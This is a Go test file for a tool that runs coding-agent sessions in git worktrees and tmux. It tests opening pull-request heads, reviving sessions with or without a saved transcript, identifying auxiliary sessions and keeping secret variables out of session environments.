		{"lola-nori-open-x", "other", false}, // wrong project
		{"lola-nori-open-x", "", false},      // no project resolved
	}
	for _, c := range cases {
		if got := isManualSessionID(c.id, c.project); got != c.want {
			t.Errorf("isManualSessionID(%q, %q) = %v, want %v", c.id, c.project, got, c.want)
		}
	}
}

// TestOpenHappyPath: `Open` checks out a PR head in a DETACHED worktree, drops a
// plain shell (no agent), and returns a Manual/"shell" session. The custom git
// case handles the detached add (positional args differ from Create's -b form)
// and resolves FETCH_HEAD to a sha; .git is made a real dir so excludeLolaDir
// writes into <dir>/.git/info/exclude.
func TestOpenHappyPath(t *testing.T) {
	gitCases := `*"worktree add --detach"*)
  mkdir -p "$6/.git"
  exit 0
  ;;
*"rev-parse --verify --quiet FETCH_HEAD"*)
  echo deadbeefcafe
  exit 0
  ;;`
	f := newFixture(t, gitCases, "")
	f.n.Cfg.Projects[0].Env = map[string]string{"DATABASE_URL": "postgres://x"}
	f.p.Env = f.n.Cfg.Projects[0].Env
	ctx := context.Background()

	id := "lola-nori-open-pr-42"
	got, err := f.n.Open(ctx, f.p, id, "pull/42/head", "pr-42")
	if err != nil {
		t.Fatalf("Open: %v", err)
	}
	dir := filepath.Join(f.root, "nori", id)
	want := session.Session{
		ID: id, Source: "native", Kind: session.KindPR, Agentless: true, Manual: true, Project: "nori",
		Title: "manual: pr-42", Branch: "pr-42", Repo: "owner/nori",
		Worktree: dir,
		TmuxName: id, Status: "shell",
		AgentState: state.AgentShell,
	}
	if !reflect.DeepEqual(stripAxisStamps(got), want) {
		t.Errorf("session = %+v\nwant      %+v", got, want)
	}

	gitLog := loggedArgs(t, f.gitLog)
	if !strings.Contains(gitLog, "-C "+f.repo+" fetch --no-tags origin pull/42/head") {
		t.Errorf("expected a PR-head fetch:\n%s", gitLog)
	}
	if !strings.Contains(gitLog, "worktree add --detach "+dir+" deadbeefcafe") {
		t.Errorf("expected a detached worktree add:\n%s", gitLog)
	}

	// A plain shell launch that sources .lola/env — never an agent binary.
	tmuxLog := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxLog, "new-session -d -s "+id) {
		t.Errorf("expected a tmux session for the shell:\n%s", tmuxLog)
	}
	if strings.Contains(tmuxLog, "claude") || strings.Contains(tmuxLog, "prompt.md") {
		t.Errorf("a manual shell must launch no coding agent:\n%s", tmuxLog)
	}

	// .lola/env carries the project env (for running/tests) but NO secret.
	env, err := os.ReadFile(filepath.Join(dir, lolaDir, "env"))
	if err != nil {
		t.Fatalf("read .lola/env: %v", err)
	}
	if !strings.Contains(string(env), "DATABASE_URL=") {
		t.Errorf(".lola/env missing project env:\n%s", env)
	}
	if strings.Contains(string(env), "LINEAR_API_KEY") || strings.Contains(string(env), "LOLA_SESSION=") {
		t.Errorf(".lola/env must not export secrets/session for a manual shell:\n%s", env)
	}
}

// TestReviveRelaunchesOnKeptWorktree: a dead session whose worktree survives is
// brought back by re-running the tmux session in place. With no Claude
// transcript on disk it launches fresh (not --continue), and returns the
// session flipped back to working.
func TestReviveRelaunchesOnKeptWorktree(t *testing.T) {
	f := newFixture(t, "", "")
	t.Setenv("HOME", t.TempDir()) // isolate the transcript probe: none present
	id := "lola-nori-eng-42"
	if err := os.MkdirAll(filepath.Join(f.root, "nori", id, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-42", Agent: "claude", Status: "dead"}
	got, err := f.n.Revive(context.Background(), s)
	if err != nil {
		t.Fatalf("Revive: %v", err)
	}
	if got.Status != "working" {
		t.Errorf("revived status = %q, want %q", got.Status, "working")
	}
	if got.TmuxName != id {
		t.Errorf("revived TmuxName = %q, want %q", got.TmuxName, id)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "new-session -d -s "+id) {
		t.Errorf("revive must relaunch the tmux session:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "--continue") {
		t.Errorf("no transcript → must launch fresh, not resume:\n%s", tmuxCalls)
	}
}

// TestReviveResumesWhenTranscriptExists: when Claude left a transcript for the
// worktree, revive relaunches with --continue so the agent resumes its prior
// conversation instead of starting over.
func TestReviveResumesWhenTranscriptExists(t *testing.T) {
	f := newFixture(t, "", "")
	home := t.TempDir()
	t.Setenv("HOME", home)
	id := "lola-nori-eng-77"
	if err := os.MkdirAll(filepath.Join(f.root, "nori", id, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	// Claude's project-dir name embeds the escaped worktree path; the session id
	// (the worktree basename) survives escaping verbatim, so a dir containing it
	// with a .jsonl transcript is what claudeHasTranscript matches.
	proj := filepath.Join(home, ".claude", "projects", "-Users-x-worktrees-nori-"+id)
	if err := os.MkdirAll(proj, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(proj, "conv.jsonl"), []byte("{}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-77", Agent: "claude", Status: "dead"}
	if _, err := f.n.Revive(context.Background(), s); err != nil {
		t.Fatalf("Revive: %v", err)
	}
	if tmuxCalls := loggedArgs(t, f.tmuxLog); !strings.Contains(tmuxCalls, "--continue") {
		t.Errorf("transcript present → revive must resume via --continue:\n%s", tmuxCalls)
	}
}

// TestReviveResumesOpenCodeWhenSessionExists: when opencode saved a session for
// the worktree, revive relaunches with --continue --auto (and no --prompt) so
// the agent resumes its prior conversation instead of starting over.
func TestReviveResumesOpenCodeWhenSessionExists(t *testing.T) {
	f := newFixture(t, "", "")
	xdg := t.TempDir()
	t.Setenv("XDG_DATA_HOME", xdg)
	t.Setenv("HOME", t.TempDir()) // no claude transcript either
	id := "lola-nori-eng-78"
	dir := filepath.Join(f.root, "nori", id)
	if err := os.MkdirAll(filepath.Join(dir, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	// opencode's project dir is the worktree path with the leading "/" stripped
	// and the remaining "/" replaced by "-".
	encoded := strings.ReplaceAll(strings.TrimPrefix(dir, "/"), "/", "-")
	info := filepath.Join(xdg, "opencode", "project", encoded, "storage", "session", "info")
	if err := os.MkdirAll(info, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(info, "ses_test.json"), []byte("{}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-78", Agent: "opencode", Status: "dead"}
	if _, err := f.n.Revive(context.Background(), s); err != nil {
		t.Fatalf("Revive: %v", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "--continue") || !strings.Contains(tmuxCalls, "--auto") {
		t.Errorf("saved opencode session → revive must resume via --continue --auto:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "--prompt") {
		t.Errorf("opencode resume must not pass --prompt (broken with --continue upstream):\n%s", tmuxCalls)
	}
}

// TestReviveOpenCodeFreshWithoutSession: an opencode session with no saved
// opencode session launches fresh (the --prompt briefing, no --continue).
func TestReviveOpenCodeFreshWithoutSession(t *testing.T) {
	f := newFixture(t, "", "")
	t.Setenv("XDG_DATA_HOME", t.TempDir())
	t.Setenv("HOME", t.TempDir())
	id := "lola-nori-eng-79"
	if err := os.MkdirAll(filepath.Join(f.root, "nori", id, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-79", Agent: "opencode", Status: "dead"}
	if _, err := f.n.Revive(context.Background(), s); err != nil {
		t.Fatalf("Revive: %v", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "--prompt") {
		t.Errorf("no saved opencode session → revive must launch fresh with --prompt:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "--continue") {
		t.Errorf("no saved opencode session → must not resume:\n%s", tmuxCalls)
	}
}

// plantOpencodeDB creates a real minimal opencode SQLite session store at
// <xdg>/opencode/opencode.db with the given rows (directory, parent_id).
func plantOpencodeDB(t *testing.T, xdg string, rows []struct{ dir, parent string }) {
	t.Helper()
	if _, err := exec.LookPath("sqlite3"); err != nil {
		t.Skip("sqlite3 not on PATH")
	}
	dir := filepath.Join(xdg, "opencode")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	db := filepath.Join(dir, "opencode.db")
	args := []string{db, "CREATE TABLE session (id text PRIMARY KEY, parent_id text, directory text NOT NULL);"}
	for i, r := range rows {
		args = append(args, fmt.Sprintf("INSERT INTO session (id, parent_id, directory) VALUES ('ses_%d', %s, '%s');",
			i, sqlNull(r.parent), r.dir))
	}
	if out, err := exec.Command("sqlite3", args...).CombinedOutput(); err != nil {
		t.Fatalf("plant opencode db: %v\n%s", err, out)
	}
}

// sqlNull renders s as a SQL literal, NULL for the empty string.
func sqlNull(s string) string {
	if s == "" {
		return "NULL"
	}
	return "'" + s + "'"
}

// TestReviveResumesOpenCodeFromSQLite: current opencode builds store sessions
// in SQLite (<data-root>/opencode/opencode.db, table session, column
// directory); a root session (parent_id NULL) for the worktree makes revive
// resume via --continue --auto.
func TestReviveResumesOpenCodeFromSQLite(t *testing.T) {
	f := newFixture(t, "", "")
	xdg := t.TempDir()
	t.Setenv("XDG_DATA_HOME", xdg)
	t.Setenv("HOME", t.TempDir())
	id := "lola-nori-eng-80"
	dir := filepath.Join(f.root, "nori", id)
	if err := os.MkdirAll(filepath.Join(dir, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	plantOpencodeDB(t, xdg, []struct{ dir, parent string }{{dir, ""}})
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-80", Agent: "opencode", Status: "dead"}
	if _, err := f.n.Revive(context.Background(), s); err != nil {
		t.Fatalf("Revive: %v", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "--continue") || !strings.Contains(tmuxCalls, "--auto") {
		t.Errorf("root session in the SQLite store → revive must resume via --continue --auto:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "--prompt") {
		t.Errorf("opencode resume must not pass --prompt:\n%s", tmuxCalls)
	}
}

// TestReviveOpenCodeFreshWhenDBHasNoRootSession: the SQLite store exists but
// holds only a child session (parent_id set) for the worktree — --continue
// picks root sessions only, so revive launches fresh.
func TestReviveOpenCodeFreshWhenDBHasNoRootSession(t *testing.T) {
	f := newFixture(t, "", "")
	xdg := t.TempDir()
	t.Setenv("XDG_DATA_HOME", xdg)
	t.Setenv("HOME", t.TempDir())
	id := "lola-nori-eng-81"
	dir := filepath.Join(f.root, "nori", id)
	if err := os.MkdirAll(filepath.Join(dir, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	plantOpencodeDB(t, xdg, []struct{ dir, parent string }{{dir, "ses_0"}})
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-81", Agent: "opencode", Status: "dead"}
	if _, err := f.n.Revive(context.Background(), s); err != nil {
		t.Fatalf("Revive: %v", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "--prompt") {
		t.Errorf("no root session in the SQLite store → revive must launch fresh with --prompt:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "--continue") {
		t.Errorf("no root session in the SQLite store → must not resume:\n%s", tmuxCalls)
	}
}

// TestReviveOpenCodeSeamConsulted: the SQLite seam is what answers the resume
// gate — an empty db file (no tables, so the real query would fail) plus a
// seam override returning true makes revive resume. Proves the wiring without
// sqlite3.
func TestReviveOpenCodeSeamConsulted(t *testing.T) {
	f := newFixture(t, "", "")
	xdg := t.TempDir()
	t.Setenv("XDG_DATA_HOME", xdg)
	t.Setenv("HOME", t.TempDir())
	id := "lola-nori-eng-82"
	dir := filepath.Join(f.root, "nori", id)
	if err := os.MkdirAll(filepath.Join(dir, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(xdg, "opencode"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(xdg, "opencode", "opencode.db"), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	orig := opencodeSessionInDB
	opencodeSessionInDB = func(ctx context.Context, db, dir string) bool { return true }
	defer func() { opencodeSessionInDB = orig }()
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-82", Agent: "opencode", Status: "dead"}
	if _, err := f.n.Revive(context.Background(), s); err != nil {
		t.Fatalf("Revive: %v", err)
	}
	tmuxCalls := loggedArgs(t, f.tmuxLog)
	if !strings.Contains(tmuxCalls, "--continue") || !strings.Contains(tmuxCalls, "--auto") {
		t.Errorf("seam says a session exists → revive must resume via --continue --auto:\n%s", tmuxCalls)
	}
	if strings.Contains(tmuxCalls, "--prompt") {
		t.Errorf("opencode resume must not pass --prompt:\n%s", tmuxCalls)
	}
}

// TestReviveWorktreeGoneErrors: with the worktree removed there is nothing to
// resume, so Revive errors (and never touches tmux) rather than launching into
// a missing directory.
func TestReviveWorktreeGoneErrors(t *testing.T) {
	f := newFixture(t, "", "")
	s := session.Session{ID: "lola-nori-eng-99", Project: "nori", Agent: "claude"}
	if _, err := f.n.Revive(context.Background(), s); err == nil {
		t.Fatal("Revive must error when the worktree is gone")
	}
	if got := loggedArgs(t, f.tmuxLog); strings.Contains(got, "new-session") {
		t.Errorf("Revive must not start a tmux session when the worktree is gone:\n%s", got)
	}
}

// A tmux session belonging to some parent lola session — an embedded shell tab
// or a review pane — is never a session of its own. Adoption drops both from
// its scan, which is what keeps a held-open review pane from being reported as
// an orphan after every daemon restart.
func TestIsAuxSession(t *testing.T) {
	for _, tc := range []struct {
		name string
		aux  bool
	}{
		{"lola-nori-app-nor-357", false},
		{"lola-nori-app-nor-357-shell-1", true},
		{"lola-nori-app-nor-357-review", true},
		{"lola-nori-app-nor-357-dev-1", true},
		{"lola-nori-app-nor-357-dev-12", true},
		{"lola-open-dev-branch", false}, // a session whose branch merely says "dev"
		{"lola-nori-app-nor-357-dev", false},
		{"lola-open-review-tool-1", false}, // a session whose branch merely says "review"
		{"lola-nori-app-nor-357-reviewer", false},
	} {
		if got := IsAuxSession(tc.name); got != tc.aux {
			t.Errorf("IsAuxSession(%q) = %v, want %v", tc.name, got, tc.aux)
		}
	}
}

func TestReviveCodexSelectsOnlyWorktreeHistory(t *testing.T) {
	for _, tc := range []struct {
		name     string
		history  string
		matching bool
		resume   bool
	}{
		{"empty", "", false, false},
		{"shared matching", "shared", true, true},
		{"project home", "shared", true, true},
		{"shared unrelated", "shared", false, false},
		{"legacy matching", "legacy", true, true},
		{"legacy unrelated", "legacy", false, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newFixture(t, "", "")
			home := t.TempDir()
			t.Setenv("CODEX_HOME", home)
			if tc.name == "project home" {
				home = t.TempDir()
				f.n.Cfg.Projects[0].Env = map[string]string{"CODEX_HOME": home}
			}
			id := "lola-nori-eng-42"
			dir := filepath.Join(f.root, "nori", id)
			legacy := filepath.Join(dir, lolaDir, "codex")
			if err := os.MkdirAll(legacy, 0o700); err != nil {
				t.Fatal(err)
			}
			originalEnv := "LOLA_SESSION=" + id + "\nLINEAR_API_KEY='retained secret'\nMULTILINE='value\nCODEX_HOME=embedded text'\nCODEX_HOME=" + shQuote(legacy) + "\n"
			if err := os.WriteFile(filepath.Join(dir, lolaDir, "env"), []byte(originalEnv), 0o600); err != nil {
				t.Fatal(err)
			}
			if tc.history != "" {
				recordHome := home
				if tc.history == "legacy" {
					recordHome = legacy
				}
				folder := filepath.Join(recordHome, "sessions", "2026", "09", "05")
				if err := os.MkdirAll(folder, 0o700); err != nil {
					t.Fatal(err)
				}
				cwd := dir
				if !tc.matching {
					cwd = filepath.Join(f.root, "another-session")
				}
				meta, _ := json.Marshal(map[string]any{"type": "session_meta", "payload": map[string]string{"cwd": cwd, "source": "cli"}})
				if err := os.WriteFile(filepath.Join(folder, "rollout-example.jsonl"), append(meta, '\n'), 0o600); err != nil {
					t.Fatal(err)
				}
			}
			s := session.Session{ID: id, Project: "nori", Issue: "ENG-42", Agent: "codex"}
			if _, err := f.n.Revive(context.Background(), s); err != nil {
				t.Fatal(err)
			}
			calls := loggedArgs(t, f.tmuxLog)
			if got := strings.Contains(calls, "resume --last"); got != tc.resume {
				t.Errorf("resume = %v, want %v: %s", got, tc.resume, calls)
			}
			wantHome := home
			if tc.history == "legacy" && tc.matching {
				wantHome = legacy
			}
			env := readFile(t, filepath.Join(dir, lolaDir, "env"))
			if !strings.Contains(env, "CODEX_HOME="+shQuote(wantHome)+"\n") ||
				!strings.HasPrefix(env, originalEnv) {
				t.Error("revive must select the proper home and preserve other environment assignments")
			}
		})
	}
}

func TestUserCodexHomeDefaultsToUserConfiguration(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("CODEX_HOME", "")
	if got := userCodexHome(); got != filepath.Join(home, ".codex") {
		t.Errorf("home = %q", got)
	}
}

func TestCodexResumeIgnoresNonInteractiveHistory(t *testing.T) {
	for _, source := range []string{`"exec"`, `{"subagent":{"other":"review"}}`, `null`} {
		t.Run(source, func(t *testing.T) {
			home := t.TempDir()
			if err := os.Mkdir(filepath.Join(home, "sessions"), 0o700); err != nil {
				t.Fatal(err)
			}
			body := `{"type":"session_meta","payload":{"cwd":"/worktree","source":` + source + `}}` + "\n"
			if err := os.WriteFile(filepath.Join(home, "sessions", "review.jsonl"), []byte(body), 0o600); err != nil {
				t.Fatal(err)
			}
			if codexHasSession(context.Background(), home, "/worktree") {
				t.Fatal("noninteractive history must not enable resume --last")
			}
		})
	}
}

func TestCodexResumeProbeHonorsCancellation(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	home := t.TempDir()
	if err := os.Mkdir(filepath.Join(home, "sessions"), 0o700); err != nil {
		t.Fatal(err)
	}
	body := `{"type":"session_meta","payload":{"cwd":"/worktree","source":"cli"}}` + "\n"
	if err := os.WriteFile(filepath.Join(home, "sessions", "rollout.jsonl"), []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	if codexHasSession(ctx, home, "/worktree") {
		t.Fatal("canceled probe must not enable resume")
	}
}

// The record must say what the launch did. ssh's production rule reads it, so a
// record still saying "docker" over an agent now on the host would pass that rule.
func TestReviveRecordsTheSandboxItLaunchedWith(t *testing.T) {
	f := newFixture(t, "", "")
	t.Setenv("HOME", t.TempDir())
	removed := []string{}
	f.n.RemoveContainer = func(_ context.Context, id string) error {
		removed = append(removed, id)
		return nil
	}
	id := "lola-nori-eng-90"
	if err := os.MkdirAll(filepath.Join(f.root, "nori", id, lolaDir), 0o700); err != nil {
		t.Fatal(err)
	}
	s := session.Session{ID: id, Source: "native", Project: "nori", Issue: "ENG-90", Agent: "claude", Sandbox: config.SandboxDocker}
	got, err := f.n.Revive(context.Background(), s)
	if err != nil {
		t.Fatal(err)
	}
	if got.Sandbox != "" {
		t.Fatalf("the project has no sandbox, and the record says %q", got.Sandbox)
	}
	if len(removed) != 1 || removed[0] != id {
		t.Fatalf("old container not removed: %v", removed)
	}
}

// TestSpawnRequirePlanGatesAndBriefs: a require_plan project's session is born
// at PlanGate=planning and its prompt.md teaches `lola plan-gate submit`; an ungated
// project gets neither.
func TestSpawnRequirePlanGatesAndBriefs(t *testing.T) {
	f := newFixture(t, "", "")
	f.p.RequirePlan = true
	s, err := f.n.Spawn(context.Background(), f.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	if s.PlanGate != session.PlanPlanning {
		t.Fatalf("gate = %q, want planning", s.PlanGate)
	}
	prompt := readFile(t, filepath.Join(f.root, "nori", "lola-nori-eng-42", ".lola", "prompt.md"))
	if !strings.Contains(prompt, "## Plan approval") || !strings.Contains(prompt, " plan-gate submit <<'EOF'") {
		t.Fatalf("prompt.md must carry the plan briefing:\n%s", prompt)
	}

	g := newFixture(t, "", "")
	s, err = g.n.Spawn(context.Background(), g.p, issueENG42(), "")
	if err != nil {
		t.Fatalf("Spawn: %v", err)
	}
	if s.PlanGate != session.PlanNone {
		t.Fatalf("an ungated project must not gate: %q", s.PlanGate)
	}
	if p := readFile(t, filepath.Join(g.root, "nori", "lola-nori-eng-42", ".lola", "prompt.md")); strings.Contains(p, "Plan approval") {
		t.Fatal("an ungated project must not get the plan briefing")
	}
}

func TestRollbackAfterExpiredLaunchStillChecksAndRemovesWorktree(t *testing.T) {
	f := newFixture(t, "", "")
	dir := filepath.Join(f.root, f.p.Name, "lola-nori-timeout")
	if err := os.MkdirAll(dir, 0700); err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if err := f.n.rollbackWorktree(ctx, f.p, dir, ""); err != nil {
		t.Fatal(err)
	}
	calls := loggedArgs(t, f.gitLog)
	if !strings.Contains(calls, "status --porcelain") || !strings.Contains(calls, "worktree remove "+dir) || strings.Contains(calls, "--force") {
		t.Fatalf("unsafe rollback: %s", calls)
	}
}

func TestWorkReviveScrubsRotatedAliasesAfterSourcingSavedEnvironment(t *testing.T) {
	t.Setenv("LOLA_HOME", t.TempDir())
	t.Setenv("HOME", t.TempDir())
	f := newFixture(t, "", "")
	f.p.Env = map[string]string{"FUTURE_TRACKER": "old-value", "NORMAL": "keep"}
	worker, err := f.n.OpenManualAgent(WithoutLinear(t.Context()), f.p, "lola-nori-open-test", "test", "main", "Work.", "claude")
	if err != nil {
		t.Fatal(err)
	}
	tab, err := f.n.OpenAgentTab(t.Context(), f.p, "lola-local-work-revive", worker)
	if err != nil {
		t.Fatal(err)
	}
	f.n.Cfg.Linear.APIKeyEnv = "FUTURE_TRACKER"
	f.n.Cfg.LinearAgent.ClientSecretEnv = "NEW_CLIENT"
	t.Setenv("NEW_CLIENT", "ambient")
	f.n.ClaudeBin = filepath.Join(t.TempDir(), "fake-agent")
	if err = os.WriteFile(f.n.ClaudeBin, []byte("#!/bin/sh\ntest -z \"$FUTURE_TRACKER$NEW_CLIENT\" && test \"$NORMAL\" = keep\n"), 0700); err != nil {
		t.Fatal(err)
	}
	if _, err = f.n.Revive(t.Context(), worker); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(loggedArgs(t, f.tmuxLog), "unset FUTURE_TRACKER") {
		t.Fatal("primary revival did not scrub rotated alias")
	}
	cmd := exec.Command("sh", "-c", f.n.withoutLinear().launchLine(f.p.Name, worker.ID, agent.Claude, "", "", false))
	cmd.Dir = worker.Worktree
	if b, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("primary launch: %v %s", err, b)
	}
	if _, err = f.n.Revive(t.Context(), tab); err != nil {
		t.Fatal(err)
	}
	dir, err := localArtifacts(tab.ID)
	if err != nil {
		t.Fatal(err)
	}
	cmd = exec.Command("sh", filepath.Join(dir, "launch"))
	cmd.Dir = tab.AgentCWD
	if b, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("tab launch: %v %s", err, b)
	}
}
